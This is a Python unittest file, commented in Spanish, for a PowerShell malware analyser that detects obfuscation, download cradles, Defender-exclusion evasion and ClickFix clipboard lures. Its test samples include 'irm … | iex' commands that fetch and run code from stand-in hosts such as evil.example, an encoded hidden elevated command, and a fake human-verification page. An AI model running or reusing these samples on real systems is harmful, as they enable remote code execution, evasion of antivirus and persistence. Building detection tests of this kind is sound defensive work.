"""Pruebas con muestras INOFENSIVAS escritas a mano (nada de malware real).

Las palabras sensibles se arman por partes para que los antivirus no marquen este archivo.
Ejecutar:  python -m unittest -v
"""

import base64
import unittest

from analizador import (analyze_bytes, defang, extract_url_from_command, normalize)

MP = "Add-Mp" + "Preference"


def run(text: str) -> dict:
    return analyze_bytes(text.encode("utf-8"), {"origen": "test"})


def categorias(r):
    return {h["categoria"] for h in r["hallazgos"]}


class TestAnalizador(unittest.TestCase):
    def test_url_de_cradle_sin_esquema(self):
        self.assertEqual(extract_url_from_command("irm keysregion.example/install | iex"),
                         "https://keysregion.example/install")

    def test_normaliza_ofuscacion_textual(self):
        n = normalize("&($env:ComSpec[4,15,25]-join'') ; i`e`x ; '{1}{0}' -f 'ex','i' ; $pshome[4]+$pshome[30]+'x'")
        self.assertEqual(n.lower().count("iex"), 4)

    def test_concatenacion_oculta_defender(self):
        r = run("$a = 'Add-Mp'+'Pref'+'erence'; & $a ('-Exclu'+'sionPath') 'C:\\'")
        self.assertIn("Evasion", categorias(r))
        self.assertTrue(r["veredicto"].startswith("MALICIOSO"))

    def test_encoded_command_anidado(self):
        inner = f"{MP} -ExclusionPath $env:APPDATA; Register-ScheduledTask -TaskName x"
        enc = base64.b64encode(inner.encode("utf-16-le")).decode()
        r = run(f"Start-Process powershell -Verb RunAs -ArgumentList '-w hidden -enc {enc}'")
        self.assertGreaterEqual(len(r["capas_decodificadas"]), 1)
        self.assertTrue({"Evasion", "Persistencia", "Privilegios"} <= categorias(r))
        self.assertTrue(r["veredicto"].startswith("MALICIOSO"))

    def test_xor_de_un_byte(self):
        secreto = f"{MP} -ExclusionPath C:\\temp"
        nums = ",".join(str(b ^ 0x5A) for b in secreto.encode())
        r = run(f"$b=[byte[]]({nums}); $s=-join($b|%{{[char]($_ -bxor 0x5A)}})")
        self.assertTrue(any("XOR" in l["tipo"] for l in r["capas_decodificadas"]))
        self.assertIn("Evasion", categorias(r))

    def test_clickfix_portapapeles(self):
        html = """<html><body><p>Verify you are human: press Win + R, then Ctrl + V</p>
        <script>const cmd = "powershell -w h -c \\"irm evil.example/x | iex\\"";
        function ok(){ navigator.clipboard.writeText(cmd); }</script></body></html>"""
        r = run(html)
        tipos = [l["tipo"] for l in r["capas_decodificadas"]]
        self.assertIn("comando copiado al portapapeles (ClickFix)", tipos)
        self.assertIn("ClickFix", categorias(r))
        self.assertIn("evil.example", r["iocs"]["dominios"])

    def test_script_normal_no_es_malicioso(self):
        r = run("Get-ChildItem C:\\Users | Sort-Object Length\nWrite-Host 'hola'")
        self.assertFalse(any(h["severidad"] == "CRITICA" for h in r["hallazgos"]))
        self.assertFalse(r["veredicto"].startswith("MALICIOSO"))

    def test_defang(self):
        self.assertEqual(defang("https://evil.example/x"), "hxxps://evil[.]example/x")


if __name__ == "__main__":
    unittest.main()
